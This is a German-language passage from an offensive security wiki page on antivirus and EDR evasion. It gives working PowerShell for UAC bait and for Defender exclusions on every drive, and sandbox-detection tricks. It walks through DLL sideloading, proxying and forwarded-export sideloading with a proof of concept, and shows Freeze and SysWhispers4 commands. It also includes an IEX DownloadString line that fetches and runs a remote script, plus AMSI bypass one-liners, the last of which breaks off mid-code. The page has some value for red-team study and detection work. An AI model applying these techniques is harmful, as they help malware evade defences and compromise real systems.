# <span class="translation-source-anchor" id="antivirus-av-bypass"></span>Antivirus-Umgehung (AV-Umgehung)

{{#include ../banners/hacktricks-training.md}}

**Diese Seite wurde ursprünglich verfasst von** [**@m2rc_p**](https://twitter.com/m2rc_p)!

## <span class="translation-source-anchor" id="stop-defender"></span>Defender stoppen

- [defendnot](https://github.com/es3n1n/defendnot): Ein Tool, das Windows Defender außer Betrieb setzt.
- [no-defender](https://github.com/es3n1n/no-defender): Ein Tool, das Windows Defender außer Betrieb setzt, indem es ein anderes Antivirenprogramm vortäuscht.
- [Defender deaktivieren, wenn Sie Administrator sind](basic-powershell-for-pentesters/README.md)

### <span class="translation-source-anchor" id="installer-style-uac-bait-before-tampering-with-defender"></span>UAC-Köder im Stil eines Installationsprogramms, bevor Defender manipuliert wird

Öffentliche Loader, die sich als Spiel-Cheats tarnen, werden häufig als unsignierte Node.js/Nexe-Installationsprogramme ausgeliefert, die zunächst **den Benutzer zur Rechteerweiterung auffordern** und erst danach Defender außer Gefecht setzen. Der Ablauf ist einfach:

1. Mit `net session` prüfen, ob Administratorrechte vorliegen. Der Befehl ist nur erfolgreich, wenn der aufrufende Prozess über Administratorrechte verfügt. Ein Fehler bedeutet also, dass der Loader als Standardbenutzer ausgeführt wird.
2. Sich sofort mit dem Verb `RunAs` neu starten, um die erwartete UAC-Zustimmungsaufforderung auszulösen und dabei die ursprüngliche Befehlszeile beizubehalten.

```powershell
if (-not (net session 2>$null)) {
    powershell -WindowStyle Hidden -Command "Start-Process cmd.exe -Verb RunAs -WindowStyle Hidden -ArgumentList '/c ""`<path_to_loader`>""'"
    exit
}
```

Die Opfer glauben bereits, dass sie „gecrackte“ Software installieren. Daher stimmen sie der Aufforderung meist zu und gewähren der Malware so die Rechte, die sie zum Ändern der Defender-Richtlinie benötigt.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="blanket-mppreference-exclusions-for-every-drive-letter"></span>Pauschale `MpPreference`-Ausnahmen für jeden Laufwerksbuchstaben

Nach der Rechteerweiterung maximieren Angriffsketten nach Art von GachiLoader die blinden Flecken von Defender, anstatt den Dienst direkt zu deaktivieren. Zuerst beendet der Loader den GUI-Watchdog (`taskkill /F /IM SecHealthUI.exe`) und richtet dann **extrem weit gefasste Ausnahmen** ein, sodass Benutzerprofile, Systemverzeichnisse und Wechseldatenträger nicht mehr gescannt werden können:

```powershell
$targets = @('C:\Users\', 'C:\ProgramData\', 'C:\Windows\')
Get-PSDrive -PSProvider FileSystem | ForEach-Object { $targets += $_.Root }
$targets | Sort-Object -Unique | ForEach-Object { Add-MpPreference -ExclusionPath $_ }
Add-MpPreference -ExclusionExtension '.sys'
```

Wichtige Beobachtungen:

- Die Schleife durchläuft alle eingehängten Dateisysteme (D:\, E:\, USB-Sticks usw.), sodass **jede künftig irgendwo auf dem Datenträger abgelegte Payload ignoriert wird**.
- Der Ausschluss der Erweiterung `.sys` ist vorausschauend – Angreifer halten sich damit die Möglichkeit offen, später unsignierte Treiber zu laden, ohne Defender erneut anfassen zu müssen.
- Alle Änderungen werden unter `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions` gespeichert. Dadurch können spätere Phasen überprüfen, ob die Ausnahmen bestehen bleiben, oder sie erweitern, ohne die UAC erneut auszulösen.

Da kein Defender-Dienst beendet wird, melden oberflächliche Integritätsprüfungen weiterhin „Antivirus aktiv“, obwohl die Echtzeitüberwachung diese Pfade nie scannt.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="av-evasion-methodology"></span>**Methodik zur Umgehung von Antivirenprogrammen**

Antivirenprogramme verwenden derzeit verschiedene Methoden, um festzustellen, ob eine Datei schädlich ist: statische Erkennung, dynamische Analyse und bei den fortschrittlicheren EDRs Verhaltensanalyse.

### <span class="translation-source-anchor" id="static-detection"></span>**Statische Erkennung**

Bei der statischen Erkennung werden bekannte schädliche Zeichenfolgen oder Bytefolgen in einer Binärdatei oder einem Skript identifiziert. Außerdem werden Informationen direkt aus der Datei extrahiert (z. B. Dateibeschreibung, Firmenname, digitale Signaturen, Symbol, Prüfsumme usw.). Das bedeutet, dass Sie mit bekannten öffentlichen Tools leichter entdeckt werden können, da diese wahrscheinlich bereits analysiert und als schädlich eingestuft wurden. Es gibt mehrere Möglichkeiten, diese Art der Erkennung zu umgehen:

- **Verschlüsselung**

Wenn Sie die Binärdatei verschlüsseln, kann AV Ihr Programm nicht erkennen. Sie benötigen jedoch eine Art Loader, der das Programm entschlüsselt und im Arbeitsspeicher ausführt.

- **Verschleierung**

Manchmal reicht es aus, einige Zeichenfolgen in Ihrer Binärdatei oder Ihrem Skript zu ändern, damit AV sie nicht mehr erkennt. Je nachdem, was Sie verschleiern möchten, kann dies jedoch zeitaufwendig sein.

- **Benutzerdefinierte Tools**

Wenn Sie eigene Tools entwickeln, gibt es keine bekannten schädlichen Signaturen. Das kostet jedoch viel Zeit und Mühe.

> [!TIP]
> Eine gute Möglichkeit, die statische Erkennung durch Windows Defender zu überprüfen, ist [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck). Dabei wird die Datei in mehrere Abschnitte aufgeteilt und Defender angewiesen, jeden davon einzeln zu scannen. So erfahren Sie genau, welche Zeichenfolgen oder Bytes in Ihrer Binärdatei markiert werden.

Ich empfehle Ihnen dringend, sich diese [YouTube-Playlist](https://www.youtube.com/playlist?list=PLj05gPj8rk_pkb12mDe4PgYZ5qPxhGKGf) zur praktischen AV-Umgehung anzusehen.

### <span class="translation-source-anchor" id="offline-pe-feature-tests-for-static-classifiers"></span>Offline-Tests von PE-Merkmalen für statische Klassifikatoren

Gepackte oder verschlüsselte Payload-Bytes sind nur eine Eingabe für einen statischen Klassifikator. EMBER2024 extrahiert PE-Merkmale, darunter Importe, Exporte, Abschnitte, Header und Authenticode-Daten.<sup>[[48]](#references)</sup> In einem Loader-Experiment senkte das Hinzufügen von 141 harmlos wirkenden Importen den EMBER2024-Schadsoftware-Score um 93 %, während mit Schadsoftware verbundene Importe ihn erhöhten. Dies ist ein Ergebnis für dieses Modell und diese Samples und keine verlässliche Umgehung eines bestimmten AV-/EDR-Produkts.<sup>[[50]](#references)</sup>

Ändern Sie bei einem autorisierten Loader-Test die Payload und den Ausführungspfad nicht, variieren Sie pro Variante jeweils nur eine vorgesehene Build-Variable und vergleichen Sie die Scores offline. Untersuchen Sie die resultierenden PE-Merkmale, da eine Build-Änderung mehr als eine Merkmalsgruppe beeinflussen kann.<sup>[[49]](#references)[[50]](#references)</sup> Damit vorgesehene Importe in der IAT verbleiben, rufen Sie die ausgewählten Win32-APIs aus erreichbarem Code auf. Variieren Sie die Auswahl und verteilen Sie die Aufrufstellen auf verschiedene Builds, statt eine feste Tarnfunktion zu erstellen, die zu einer Signatur werden kann. Das Experiment ergab außerdem niedrigere Scores bei gültiger Codesignierung, Exporteinträgen und mehr Funktionen, die `.pdata` vergrößern; eine ungültige Signierung hatte kaum Auswirkungen, und der Effekt von `.pdata` war gering.<sup>[[50]](#references)</sup>

Das Paket `thrember` bietet Funktionen zur Merkmalsextraktion und Benchmark-Modelle. Installieren Sie das Paket und verwenden Sie dann `thrember.download_models("models")` mit einem vorhandenen Verzeichnis `models`. Führen Sie anschließend den Scorer aus dem übergeordneten Verzeichnis aus: Der Download-Helfer ändert das aktuelle Arbeitsverzeichnis. Der PE-Klassifikator kann ein Verzeichnis mit Builds bewerten, ohne sie an einen Scandienst zu übermitteln:<sup>[[48]](#references)</sup>

```python
from pathlib import Path
import lightgbm as lgb
import thrember

model = lgb.Booster(model_file="models/EMBER2024_PE.model")
for sample in sorted(Path("builds").glob("*.exe")):
    print(sample, thrember.predict_sample(model, sample.read_bytes()))
```

Behalten Sie beim Vergleich die Versionen des Modells und des Merkmalsextraktors unverändert. Ein niedrigerer Offline-Score zeigt lediglich, wie dieser Klassifikator auf die geänderte Binärdatei reagiert; er beweist nicht, dass Verhaltensanalysen, Emulation oder ein anderes Modell eines Anbieters umgangen werden.<sup>[[49]](#references)[[50]](#references)</sup> Informationen zu [buildspezifischem Polymorphismus und zur Tarnung der äußeren Binärdatei in virtualisierten Payloads](virtualized-payload-execution.md#camouflaging-the-outer-go-executable) finden Sie im separaten Ausführungsmodell.

### <span class="translation-source-anchor" id="dynamic-analysis"></span>**Dynamische Analyse**

Bei der dynamischen Analyse führt das Antivirenprogramm (AV) Ihre Binärdatei in einer Sandbox aus und überwacht sie auf bösartige Aktivitäten (z. B. den Versuch, die Passwörter Ihres Browsers zu entschlüsseln und auszulesen, einen Minidump von LSASS zu erstellen usw.). Dieser Teil kann etwas schwieriger sein, aber hier sind einige Möglichkeiten, Sandboxes zu umgehen.

- **Vor der Ausführung warten** Je nach Implementierung kann dies eine hervorragende Möglichkeit sein, die dynamische Analyse des AV zu umgehen. AVs haben nur sehr wenig Zeit, Dateien zu scannen, damit der Arbeitsablauf der Nutzer nicht unterbrochen wird. Lange Wartezeiten können daher die Analyse von Binärdateien stören. Das Problem ist, dass viele AV-Sandboxes die Wartezeit je nach Implementierung einfach überspringen können.
- **Systemressourcen prüfen** Sandboxes verfügen normalerweise nur über sehr wenige Ressourcen (z. B. < 2 GB RAM), da sie sonst den Computer des Nutzers verlangsamen könnten. Hier können Sie auch sehr kreativ werden, etwa indem Sie die CPU-Temperatur oder sogar die Lüfterdrehzahl prüfen – nicht alles davon ist in der Sandbox implementiert.
- **Maschinenspezifische Prüfungen** Wenn Sie einen Nutzer ins Visier nehmen möchten, dessen Arbeitsplatzrechner der Domäne „contoso.local“ angehört, können Sie die Domäne des Computers überprüfen, um festzustellen, ob sie mit der von Ihnen angegebenen übereinstimmt. Ist dies nicht der Fall, können Sie Ihr Programm beenden lassen.

Wie sich herausstellt, lautet der Computername der Sandbox von Microsoft Defender HAL9TH. Sie können also vor der Ausführung Ihrer Malware den Computernamen überprüfen. Lautet er HAL9TH, befinden Sie sich in der Sandbox von Defender und können Ihr Programm beenden lassen.

<figure><img src="../images/image (209).png" alt=""><figcaption><p>Quelle: <a href="https://youtu.be/StSLxFbVz0M?t=1439">https://youtu.be/StSLxFbVz0M?t=1439</a></p></figcaption></figure>

Einige weitere wirklich gute Tipps von [@mgeeky](https://twitter.com/mariuszbit) zum Umgehen von Sandboxes

<figure><img src="../images/image (248).png" alt=""><figcaption><p><a href="https://discord.com/servers/red-team-vx-community-1012733841229746240">Red Team VX Discord</a> #malware-dev-Kanal</p></figcaption></figure>

Wie wir in diesem Beitrag bereits gesagt haben, werden **öffentliche Tools** früher oder später **erkannt**. Sie sollten sich also fragen:

Wenn Sie beispielsweise LSASS auslesen möchten, **müssen Sie dafür wirklich Mimikatz verwenden**? Oder könnten Sie ein weniger bekanntes Projekt verwenden, das LSASS ebenfalls ausliest?

Die richtige Antwort ist wahrscheinlich die zweite Möglichkeit. Mimikatz ist wohl eines der – wenn nicht sogar das – am häufigsten von AVs und EDRs erkannten Schadprogramme. Das Projekt selbst ist zwar großartig, aber es ist auch ein Albtraum, damit AVs zu umgehen. Suchen Sie daher nach Alternativen, mit denen Sie Ihr Ziel erreichen können.

> [!TIP]
> Wenn Sie Ihre Payloads zur Umgehung der Erkennung verändern, sollten Sie in Defender unbedingt **die automatische Übermittlung von Samples deaktivieren** . Und bitte, wirklich: **LADEN SIE NICHTS AUF VIRUSTOTAL HOCH** , wenn Sie langfristig eine Erkennung umgehen wollen. Wenn Sie überprüfen möchten, ob eine bestimmte AV-Lösung Ihre Payload erkennt, installieren Sie sie auf einer VM, versuchen Sie, die automatische Übermittlung von Samples zu deaktivieren, und testen Sie sie dort, bis Sie mit dem Ergebnis zufrieden sind.

## EXEs vs. DLLs

Wenn möglich, sollten Sie zur Umgehung der Erkennung immer **DLLs bevorzugen**. Meiner Erfahrung nach werden DLL-Dateien normalerweise **deutlich seltener erkannt** und analysiert. Daher ist dies ein sehr einfacher Trick, um in manchen Fällen eine Erkennung zu vermeiden (sofern Ihre Payload natürlich als DLL ausgeführt werden kann).

Wie auf diesem Bild zu sehen ist, wird eine DLL-Payload von Havoc auf antiscan.me mit 4/26 erkannt, während die EXE-Payload eine Erkennungsrate von 7/26 aufweist.

<figure><img src="../images/image (1130).png" alt=""><figcaption><p>Vergleich auf antiscan.me: eine gewöhnliche Havoc-EXE-Payload gegenüber einer gewöhnlichen Havoc-DLL</p></figcaption></figure>

Nun zeigen wir einige Tricks, mit denen Sie DLL-Dateien deutlich unauffälliger einsetzen können.

## <span class="translation-source-anchor" id="dll-sideloading--proxying"></span>DLL-Sideloading und -Proxying

**DLL-Sideloading** nutzt die vom Loader verwendete DLL-Suchreihenfolge aus, indem die Zielanwendung und die schädliche Payload nebeneinander platziert werden.

Mit [Siofra](https://github.com/Cybereason/siofra) und dem folgenden PowerShell-Skript können Sie nach Programmen suchen, die für DLL-Sideloading anfällig sind:

```bash
Get-ChildItem -Path "C:\Program Files\" -Filter *.exe -Recurse -File -Name| ForEach-Object {
    $binarytoCheck = "C:\Program Files\" + $_
    C:\Users\user\Desktop\Siofra64.exe --mode file-scan --enum-dependency --dll-hijack -f $binarytoCheck
}
```

Dieser Befehl gibt die Liste der Programme aus, die in „C:\Program Files\\“ für DLL-Hijacking anfällig sind, sowie die DLL-Dateien, die sie zu laden versuchen.

Ich empfehle dringend, **selbst Programme zu erkunden, die für DLL-Hijacking bzw. DLL-Sideloading anfällig sind**. Bei korrekter Durchführung ist diese Technik ziemlich unauffällig. Wenn du jedoch öffentlich bekannte Programme für DLL-Sideloading verwendest, kannst du leicht erwischt werden.

Eine bösartige DLL mit dem Namen abzulegen, den ein Programm zu laden erwartet, reicht nicht aus, um deine Payload zu laden, da das Programm bestimmte Funktionen in dieser DLL erwartet. Um dieses Problem zu beheben, verwenden wir eine weitere Technik namens **DLL-Proxying/Weiterleitung**.

**DLL-Proxying** leitet die Aufrufe, die ein Programm tätigt, von der Proxy-DLL (der bösartigen DLL) an die Original-DLL weiter. So bleibt die Funktionalität des Programms erhalten und gleichzeitig kann deine Payload ausgeführt werden.

Ich verwende das Projekt [SharpDLLProxy](https://github.com/Flangvik/SharpDllProxy) von [@flangvik](https://twitter.com/Flangvik/).

Das sind die Schritte, die ich ausgeführt habe:

```
1. Find an application vulnerable to DLL Sideloading (siofra or using Process Hacker)
2. Generate some shellcode (I used Havoc C2)
3. (Optional) Encode your shellcode using Shikata Ga Nai (https://github.com/EgeBalci/sgn)
4. Use SharpDLLProxy to create the proxy dll (.\SharpDllProxy.exe --dll .\mimeTools.dll --payload .\demon.bin)
```

Der letzte Befehl liefert uns zwei Dateien: eine DLL-Quellcodevorlage und die umbenannte Original-DLL.

<figure><img src="../images/sharpdllproxy.gif" alt=""><figcaption></figcaption></figure>

```
5. Create a new visual studio project (C++ DLL), paste the code generated by SharpDLLProxy (Under output_dllname/dllname_pragma.c) and compile. Now you should have a proxy dll which will load the shellcode you've specified and also forward any calls to the original DLL.
```

Das sind die Ergebnisse:

<figure><img src="../images/dll_sideloading_demo.gif" alt=""><figcaption></figcaption></figure>

Sowohl unser Shellcode (mit [SGN](https://github.com/EgeBalci/sgn) kodiert) als auch die Proxy-DLL haben auf [antiscan.me](https://antiscan.me) eine Erkennungsrate von 0/26!. Ich würde das als Erfolg bezeichnen.

<figure><img src="../images/image (193).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Ich **empfehle dringend** , dir das [Twitch-VOD von S3cur3Th1sSh1t](https://www.twitch.tv/videos/1644171543) zum DLL-Sideloading sowie [ippses Video](https://www.youtube.com/watch?v=3eROsG_WNpE) anzusehen, um mehr über die besprochenen Themen zu erfahren und tiefer in die Details einzutauchen.

### <span class="translation-source-anchor" id="abusing-forwarded-exports-forwardsideloading"></span>Missbrauch weitergeleiteter Exporte (ForwardSideLoading)

Windows-PE-Module können Funktionen exportieren, die eigentlich „Weiterleitungen“ sind: Statt auf Code zu verweisen, enthält der Exporteintrag eine ASCII-Zeichenfolge im Format `TargetDll.TargetFunc`. Wenn ein Aufrufer den Export auflöst, führt der Windows-Loader Folgendes aus:

- `TargetDll` laden, falls noch nicht geladen
- `TargetFunc` daraus auflösen

Wichtige Verhaltensweisen:
- Wenn `TargetDll` eine KnownDLL ist, wird sie aus dem geschützten KnownDLLs-Namespace bereitgestellt (z. B. ntdll, kernelbase, ole32).<sup>[[15]](#references)</sup>
- Wenn `TargetDll` keine KnownDLL ist, wird die normale DLL-Suchreihenfolge verwendet. Dazu gehört auch das Verzeichnis des Moduls, das die Weiterleitung auflöst.

Dies ermöglicht eine indirekte Sideloading-Methode: Finde eine signierte DLL, die eine Funktion exportiert, die an den Namen eines Nicht-KnownDLL-Moduls weitergeleitet wird, und lege diese signierte DLL zusammen mit einer vom Angreifer kontrollierten DLL ab, deren Name genau dem Namen des weitergeleiteten Zielmoduls entspricht. Wird der weitergeleitete Export aufgerufen, löst der Loader die Weiterleitung auf und lädt deine DLL aus demselben Verzeichnis, wodurch DllMain ausgeführt wird.<sup>[[13]](#references)</sup>

Beispiel unter Windows 11:

```
keyiso.dll KeyIsoSetAuditingInterface -> NCRYPTPROV.SetAuditingInterface
```

`NCRYPTPROV.dll` ist keine KnownDLL und wird daher über die normale Suchreihenfolge aufgelöst.

PoC (kopieren und einfügen):
1) Die signierte System-DLL in einen beschreibbaren Ordner kopieren
```
copy C:\Windows\System32\keyiso.dll C:\test\
```
2) Eine bösartige `NCRYPTPROV.dll` im selben Ordner ablegen. Eine minimale DllMain reicht aus, um Code auszuführen; die weitergeleitete Funktion muss nicht implementiert werden, damit DllMain ausgelöst wird.
```c
// x64: x86_64-w64-mingw32-gcc -shared -o NCRYPTPROV.dll ncryptprov.c
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved){
    if (reason == DLL_PROCESS_ATTACH){
        HANDLE h = CreateFileA("C\\\\test\\\\DLLMain_64_DLL_PROCESS_ATTACH.txt", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if(h!=INVALID_HANDLE_VALUE){ const char *m = "hello"; DWORD w; WriteFile(h,m,5,&w,NULL); CloseHandle(h);}        
    }
    return TRUE;
}
```
3) Den Forwarder mit einer signierten LOLBin auslösen:
```
rundll32.exe C:\test\keyiso.dll, KeyIsoSetAuditingInterface
```

Beobachtetes Verhalten:
- rundll32 (signiert) lädt die Side-by-Side-Datei `keyiso.dll` (signiert)
- Beim Auflösen von `KeyIsoSetAuditingInterface` folgt der Loader dem Forwarder zu `NCRYPTPROV.SetAuditingInterface`
- Anschließend lädt der Loader `NCRYPTPROV.dll` aus `C:\test` und führt dessen `DllMain` aus
- Wenn `SetAuditingInterface` nicht implementiert ist, erhältst du erst dann einen Fehler wegen einer „fehlenden API“, nachdem `DllMain` bereits ausgeführt wurde

Tipps für die Suche:
- Konzentriere dich auf weitergeleitete Exporte, deren Zielmodul keine KnownDLL ist. KnownDLLs sind unter `HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs` aufgeführt.
- Weitergeleitete Exporte lassen sich mit Tools wie den folgenden auflisten:
```
dumpbin /exports C:\Windows\System32\keyiso.dll
# forwarders appear with a forwarder string e.g., NCRYPTPROV.SetAuditingInterface
```
- Sieh dir das Forwarder-Inventar für Windows 11 an, um mögliche Kandidaten zu finden: https://hexacorn.com/d/apis_fwd.txt<sup>[[14]](#references)</sup>

Ideen zur Erkennung und Abwehr:
- Überwache LOLBins (z. B. rundll32.exe), die signierte DLLs aus Nicht-Systempfaden laden und anschließend Nicht-KnownDLLs mit demselben Basisnamen aus diesem Verzeichnis laden
- Löse bei Prozess-/Modulketten wie dieser einen Alarm aus: `rundll32.exe` → `keyiso.dll` außerhalb des Systems → `NCRYPTPROV.dll` in benutzerbeschreibbaren Pfaden
- Setze Codeintegritätsrichtlinien (WDAC/AppLocker) durch und verbiete Schreib- und Ausführungsrechte in Anwendungsverzeichnissen

## <span class="translation-source-anchor" id="freeze"></span>[**Einfrieren**](https://github.com/optiv/Freeze)

`Freeze is a payload toolkit for bypassing EDRs using suspended processes, direct syscalls, and alternative execution methods`

Mit Freeze kannst du deinen Shellcode unauffällig laden und ausführen.

```
Git clone the Freeze repo and build it (git clone https://github.com/optiv/Freeze.git && cd Freeze && go build Freeze.go)
1. Generate some shellcode, in this case I used Havoc C2.
2. ./Freeze -I demon.bin -encrypt -O demon.exe
3. Profit, no alerts from defender
```

<figure><img src="../images/freeze_demo_hacktricks.gif" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Umgehungstechniken sind ein Katz-und-Maus-Spiel: Was heute funktioniert, kann morgen erkannt werden. Verlass dich daher nie nur auf ein einziges Tool und versuche, wenn möglich, mehrere Umgehungstechniken miteinander zu kombinieren.

## <span class="translation-source-anchor" id="directindirect-syscalls--ssn-resolution-syswhispers4"></span>Direkte/indirekte Systemaufrufe und SSN-Auflösung (SysWhispers4)

EDRs setzen häufig **Inline-Hooks im Benutzermodus** auf Systemaufruf-Stubs in `ntdll.dll`. Um diese Hooks zu umgehen, kannst du **direkte** oder **indirekte** Systemaufruf-Stubs generieren, die die korrekte **SSN** (System Service Number) laden und in den Kernelmodus wechseln, ohne den gehookten Export-Einstiegspunkt auszuführen.<sup>[[32]](#references)</sup>

**Aufrufoptionen:**
- **Direkt (eingebettet)**: Eine `syscall`-, `sysenter`- oder `SVC #0`-Anweisung im generierten Stub ausgeben (kein Aufruf eines `ntdll`-Exports).
- **Indirekt**: Zu einem vorhandenen `syscall`-Gadget innerhalb von `ntdll` springen, sodass der Kernelübergang scheinbar von `ntdll` ausgeht (nützlich zur Umgehung heuristischer Erkennung); **zufällig ausgewähltes indirektes Verfahren** wählt für jeden Aufruf ein Gadget aus einem Pool aus.
- **Egg-Hunt**: Die statische Opcode-Sequenz `0F 05` nicht in die Datei einbetten, sondern eine Systemaufruf-Sequenz zur Laufzeit auflösen.

**Hook-resistente Strategien zur SSN-Auflösung:**
- **FreshyCalls (VA-Sortierung)**: SSNs werden ermittelt, indem Syscall-Stubs nach virtueller Adresse sortiert werden, anstatt die Stub-Bytes auszulesen.
- **SyscallsFromDisk**: Eine saubere `\KnownDlls\ntdll.dll` zuordnen, SSNs aus ihrem `.text`-Abschnitt auslesen und anschließend die Zuordnung aufheben (umgeht alle Hooks im Speicher).
- **RecycledGate**: VA-sortierte SSN-Ermittlung mit Opcode-Validierung kombinieren, wenn ein Stub sauber ist; bei einem Hook auf die VA-Ermittlung zurückgreifen.
- **Hardware-Breakpoint**: DR0 auf die `syscall`-Anweisung setzen und mit einem VEH die SSN zur Laufzeit aus `EAX` erfassen, ohne gehookte Bytes zu analysieren.

Beispiel für die Verwendung von SysWhispers4:
```bash
# Indirect syscalls + hook-resistant resolution
python syswhispers.py --preset injection --method indirect --resolve recycled

# Resolve SSNs from a clean on-disk ntdll
python syswhispers.py --preset injection --method indirect --resolve from_disk --unhook-ntdll

# Hardware breakpoint SSN extraction
python syswhispers.py --functions NtAllocateVirtualMemory,NtCreateThreadEx --resolve hw_breakpoint
```

Beim Analysieren sauberer x64-`ntdll`-Syscall-Exporte zur Ermittlung einer SSN sowohl `4C 8B D1 B8` (`mov r10, rcx; mov eax, imm32`) als auch dieselbe Sequenz mit vorangestelltem `F3 0F 1E FA` (`endbr64`) berücksichtigen. Letzteres ist ein Stub mit CET-Präfix: Ein Parser, der davon ausgeht, dass die SSN immer an einem festen Offset steht, übersieht ihn. Wenn die Initialisierung des indirekten Syscalls fehlschlägt und der Loader auf `GetProcAddress` zurückgreift, können Aufrufe über diese Exporte erneut auf Hooks im Benutzermodus treffen.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="alternate-syscall-exports-in-tprtdlldll"></span>Alternative Syscall-Exporte in `tprtdll.dll`

Das Projekt gibt an, dass `tprtdll.dll` eine von Microsoft signierte DLL ist, die unter Windows 11 Build 26100 und höher in `C:\Windows\System32\` vorhanden ist. Sie hat andere Codeadressen als `ntdll.dll`; ein Hook, der nur einen `ntdll`-Syscall-Einstiegspunkt patcht, patcht daher nicht den entsprechenden `tprtdll`-Stub. Anders als die oben beschriebenen Methoden zur SSN-Auflösung lädt dieser Ansatz `tprtdll.dll` und ruft einen verfügbaren `Nt*`- oder `Zw*`-Export direkt über `GetProcAddress` auf. Prüfen Sie, ob die DLL und die erforderlichen Exporte vorhanden sind, und verwenden Sie die passenden Prototypen der NT-Funktionen.<sup>[[55]](#references)</sup>

Der PoC zur Selbstinjektion verwendet `tprtdll!NtAllocateVirtualMemoryEx`, um RW-Speicher zuzuweisen, kopiert Bytes mit `memcpy` und ändert den Speicherbereich mit `tprtdll!ZwProtectVirtualMemory` in RX. Anschließend startet er mit `tprtdll!RtlCreateUserThread` einen Thread.<sup>[[56]](#references)</sup> Die prozessübergreifende Variante benötigt ein zugängliches Handle für den Zielprozess und verwendet zum Kopieren `WriteProcessMemory`.<sup>[[57]](#references)</sup> Im Exportverzeichnis des Projekts fehlen `NtOpenProcess`, `NtWriteVirtualMemory` und `NtCreateThreadEx`; daher kann nicht jeder Injektionsvorgang einen alternativen Export verwenden.<sup>[[55]](#references)</sup>

Der PoC belegt nicht, dass `RtlCreateUserThread` ein direkter Syscall-Stub ist oder dass seine internen Aufrufe Hooks in `ntdll` umgehen, nur weil der Export aus `tprtdll` aufgelöst wurde.<sup>[[56]](#references)</sup> Das prozesübergreifende Beispiel enthält außerdem die im Injektor aufgelösten Adressen von `WinExec` und `ExitThread`; diese Adressen müssen im Zielprozess gültig sein, damit die Payload des Beispiels funktioniert.<sup>[[57]](#references)</sup>

Dies umgeht nur Hooks, die auf die entsprechenden `ntdll`-Exporte beschränkt sind; die Syscalls werden dadurch nicht vor der Überwachung auf Kernel-Ebene verborgen.<sup>[[55]](#references)</sup> Für einen Injektionsweg, der stattdessen auf Schreibzugriffe in entfernte Prozesse und neue Threads verzichtet, siehe [Thread-Namensaufruf und Hijacking wartender Threads](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="amsi-anti-malware-scan-interface"></span>AMSI (Anti-Malware-Scan-Schnittstelle)

AMSI wurde entwickelt, um „[Datei-losen Malware](https://en.wikipedia.org/wiki/Fileless_malware)“ zu verhindern. Anfangs konnten AV-Programme nur **Dateien auf Datenträgern** scannen. Wenn man also Payloads irgendwie **direkt im Speicher** ausführen konnte, konnten die AV-Programme nichts dagegen tun, da sie nicht genügend Einblick hatten.

Die AMSI-Funktion ist in diese Windows-Komponenten integriert.

- Benutzerkontensteuerung (UAC; Erhöhung der Berechtigungen für EXE-, COM- und MSI-Dateien oder ActiveX-Installationen)
- PowerShell (Skripte, interaktive Verwendung und dynamische Codeauswertung)
- Windows Script Host (wscript.exe und cscript.exe)
- JavaScript und VBScript
- Office-VBA-Makros

Dadurch können Antivirenlösungen das Skriptverhalten untersuchen, indem der Skriptinhalt unverschlüsselt und unverschleiert offengelegt wird.

Wenn Sie `IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1')` ausführen, wird in Windows Defender die folgende Warnung angezeigt.

<figure><img src="../images/image (1135).png" alt=""><figcaption></figcaption></figure>

Beachten Sie, dass `amsi:` vorangestellt wird, gefolgt vom Pfad zur ausführbaren Datei, von der das Skript ausgeführt wurde – in diesem Fall powershell.exe

Wir haben keine Datei auf die Festplatte geschrieben, wurden aber dennoch aufgrund von AMSI zur Laufzeit im Speicher erkannt.

Außerdem wird C#-Code seit **.NET 4.8** ebenfalls durch AMSI ausgeführt. Das betrifft sogar `Assembly.Load(byte[])` zum Laden von Code, der im Speicher ausgeführt wird. Deshalb empfiehlt es sich für die Ausführung im Speicher, niedrigere .NET-Versionen (wie 4.7.2 oder älter) zu verwenden, wenn Sie AMSI umgehen möchten.

Es gibt mehrere Möglichkeiten, AMSI zu umgehen:

- **Verschleierung**

Da AMSI hauptsächlich mit statischen Erkennungsverfahren arbeitet, kann das Ändern der zu ladenden Skripte eine gute Möglichkeit sein, der Erkennung zu entgehen.

AMSI kann Skripte jedoch auch dann entschleiern, wenn sie mehrere Verschleierungsebenen enthalten. Je nach Vorgehensweise kann Verschleierung daher eine schlechte Option sein. Dadurch ist das Umgehen nicht ganz einfach. Manchmal reicht es jedoch schon, ein paar Variablennamen zu ändern. Es kommt also darauf an, wie stark etwas bereits erkannt wurde.

- **AMSI-Umgehung**

Da AMSI implementiert wird, indem eine DLL in den PowerShell-Prozess (sowie in cscript.exe, wscript.exe usw.) geladen wird, lässt sie sich leicht manipulieren – sogar mit einem Benutzerkonto ohne erhöhte Berechtigungen. Aufgrund dieses Implementierungsfehlers von AMSI haben Forschende mehrere Möglichkeiten gefunden, die AMSI-Prüfung zu umgehen.

**Erzwingen eines Fehlers**

Wenn die AMSI-Initialisierung fehlschlägt (amsiInitFailed), wird für den aktuellen Prozess keine Prüfung gestartet. Ursprünglich wurde dies von [Matt Graeber](https://twitter.com/mattifestation) offengelegt. Microsoft hat eine Signatur entwickelt, um eine breitere Verwendung zu verhindern.

```bash
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

Es genügte eine einzige Zeile PowerShell-Code, um AMSI für den aktuellen PowerShell-Prozess unbrauchbar zu machen. Diese Zeile wurde natürlich von AMSI selbst erkannt. Um diese Technik anzuwenden, sind daher Änderungen erforderlich.

Hier ist eine modifizierte AMSI-Umgehung, die ich aus diesem [Github-Gist](https://gist.github.com/r00t-3xp10it/a0c6a368769eec3d3255d4814802b5db) übernommen habe.

```bash
Try{#Ams1 bypass technic nº 2
      $Xdatabase = 'Utils';$Homedrive = 'si'
      $ComponentDeviceId = "N`onP" + "ubl`ic" -join ''
